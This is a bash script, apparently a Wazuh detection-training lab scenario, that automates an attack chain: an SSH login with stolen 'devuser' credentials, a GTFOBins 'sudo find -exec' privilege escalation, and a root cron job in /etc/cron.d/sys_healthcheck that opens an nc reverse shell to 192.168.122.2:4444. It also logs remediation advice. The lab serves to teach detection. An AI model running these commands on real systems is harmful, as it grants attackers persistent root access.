#!/usr/bin/env bash
# Scenario 03: Sudo GTFOBins Privilege Escalation & Cron Persistence (Difficulty: MEDIUM)
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
source "${SCRIPT_DIR}/../lib_attack.sh" 2>/dev/null || source "${SCRIPT_DIR}/lib_attack.sh"

init_attack_log \
  "03_sudo_privesc_cron" \
  "GTFOBins Sudo Privilege Escalation & Cron Persistence" \
  "MEDIUM" \
  "Logs in quietly over SSH as devuser, abuses the NOPASSWD /usr/bin/find sudo rule (which only triggers a low-severity Level 3 Rule 5402 alert), and plants a root cron job in /etc/cron.d/." \
  "Remove /etc/sudoers.d/devuser-find, audit /etc/cron.d/ via Wazuh FIM (Rule 554), and write a custom high-severity Wazuh rule (level 12) for 'sudo find -exec'."

# Step 1: Quiet SSH login as compromised devuser
log_step 1 "T1078" "5715,5501" \
  "Quiet SSH login using compromised 'devuser' credentials (no brute-force noise)" \
  "ssh devuser@${TARGET_IP} 'sudo -l'"
RET_SUDOL=$(remote_devuser "sudo -l" 2>&1 || true)
out_msg "Droits sudo découverts" "$RET_SUDOL"

# Step 2: Failed sudo attempt before discovering find
log_step 2 "T1548.003" "5406" \
  "Unauthorized sudo attempt (devuser attempts 'sudo cat /etc/shadow' -> denied)" \
  "ssh devuser@${TARGET_IP} 'sudo -n cat /etc/shadow'"
RET_DENIED=$(remote_devuser "sudo -n cat /etc/shadow" 2>&1 || true)
out_msg "Tentative non autorisée" "$RET_DENIED"

# Step 3: GTFOBins sudo find escape to plant a malicious cron persistence job
log_step 3 "T1548.003" "5402,554" \
  "GTFOBins escalation via 'sudo /usr/bin/find -exec' to drop root persistence in /etc/cron.d/sys_healthcheck" \
  "sudo /usr/bin/find /tmp -maxdepth 0 -exec /bin/sh -c 'echo \"* * * * * root /bin/bash -c /tmp/.beacon\" > /etc/cron.d/sys_healthcheck' \\; -quit"
RET_CRON=$(remote_gtfobins_root 'echo "* * * * * root /bin/nc 192.168.122.2 4444 -e /bin/bash # c2_cron_persistence" > /etc/cron.d/sys_healthcheck && chmod 644 /etc/cron.d/sys_healthcheck && cat /etc/cron.d/sys_healthcheck' 2>&1 || true)
out_msg "Persistance Cron installée" "$RET_CRON"

finalize_attack_log

